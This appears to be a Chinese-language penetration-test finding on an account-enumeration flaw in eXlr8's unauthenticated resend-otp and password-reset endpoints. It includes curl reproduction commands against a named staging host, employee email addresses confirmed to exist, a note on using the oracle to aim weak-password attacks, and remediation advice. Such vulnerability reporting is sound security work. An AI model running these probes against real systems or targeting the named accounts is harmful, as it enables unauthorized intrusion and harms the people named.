# eXlr8 /v1/users/b2b/resend-otp：零凭据账号存在性 + OTP 生命周期回显；verify-otp 不可爆破

## 一、新 oracle：resend-otp（finding 1596 未覆盖的第二面）

`POST /v1/users/b2b/resend-otp`，零凭据（无 Authorization / Cookie / storeId 头）即可调用，DTO 解码先于鉴权。

| 输入 | 响应 |
|---|---|
| 已注册邮箱 | `200` / **143B** `{"message":"OTP has been resent successfully","retriesLeft":4,"expiresAt":"2026-11-10T22:29:06.366909225Z","currentAttempt":1,"maxAttempts":5}` |
| 不存在邮箱 | `200` / **151B** `{"message":"If the email exists, an OTP has been sent","retriesLeft":5,...,"currentAttempt":0,"maxAttempts":5}` |
| email 类型错误/缺字段 | `400` / 102B `BAD_REQUEST` |

比 request-password-reset 更强：不仅文案可分，还直接回显 `currentAttempt / maxAttempts / retriesLeft / expiresAt`，等于把 OTP 生命周期与剩余尝试次数暴露给匿名调用者。

## 二、同主机 request-password-reset 复测

- stage：存在 → 200/70B「Password reset OTP has been sent to your email address.」；不存在 → 200/96B「If the email exists in our system, you will receive a password reset OTP shortly.」；`{}` → 400/102B。
- prod 同构也成立，但**账号库与 stage 不同**：`relin.jacob@kgen.io` → 70B（存在），而 stage 的 `arun.krishna+superadmin@kgen.io` 在 prod → 96B（不存在）。枚举结果不可跨环境套用。

## 三、verify-otp：8 位 + 5 次上限 + 429 ⇒ 重置链不可爆破（负面结论）

- 零凭据能进业务 handler：`{}` → 500/123B INTERNAL_SERVER_ERROR；合法 `{email,otp}` 打不存在账号 → 500/123B。
- 前端 chunk（`b1547cf87930f099.js` / `4574f4e49db17627.js`）还原真实契约：`verifyOtp` 入参仅 `{email, otp}`，OTP 输入框规则 `len:8`（**8 位数字**，非 4-6 位）；验证成功返回 `token` 后由 `createPassword` 以 `{token, newPassword, user}` 改密。
- 连续 5 次错误 OTP → `429 {"error":"Too many requests, please try again later","errCode":"TOO_MANY_REQUESTS"}`，无 `Retry-After`；resend-otp 自报 `maxAttempts: 5`。
- ⇒ 空间 10^8、每 OTP 仅 5 次、且触发服务端限流：在线枚举/爆破 OTP **原理性不可行**。该账号存在性面只能用于瞄准弱口令与 2FA 绑定链，不能单独升级为账号接管。

## 四、复现命令

```bash
H=https://stage-platform-exlr8.exlr8now.com
# 0) 契约对照
curl -sk --noproxy '*' -X POST "$H/v1/users/b2b/resend-otp" -H 'Content-Type: application/json' --data '{}' -w '\n[%{http_code} %{size_download}]\n'   # 400/102
# 1) 存在账号
curl -sk --noproxy '*' -X POST "$H/v1/users/b2b/resend-otp" -H 'Content-Type: application/json' --data '{"email":"relin.jacob+try@kgen.io"}' -w '\n[%{http_code} %{size_download}]\n'  # 200/143 currentAttempt=1
# 2) 不存在账号
curl -sk --noproxy '*' -X POST "$H/v1/users/b2b/resend-otp" -H 'Content-Type: application/json' --data '{"email":"zz-nosuch-9f3a2c@kgen.io"}' -w '\n[%{http_code} %{size_download}]\n'  # 200/151 currentAttempt=0
# 3) verify-otp 限流（连发 5 次后 429）
```

## 五、修复建议

统一 resend-otp 两条分支的文案、状态码与字节数，删除 `currentAttempt/maxAttempts/retriesLeft` 等生命周期字段；对 verify-otp 按 邮箱+IP 双维度限流并加人机校验；OTP 输入错误不得区分「账号不存在」与「OTP 错误」。

## 六、关联

- `exlr8-b2b-request-password-reset-message-diff-account-enum`（finding 1596，同族第一面）
- `exlr8-上游-b2b-登录弱凭据验证-test-123-…`（finding 1500/1537，本 oracle 的瞄准镜）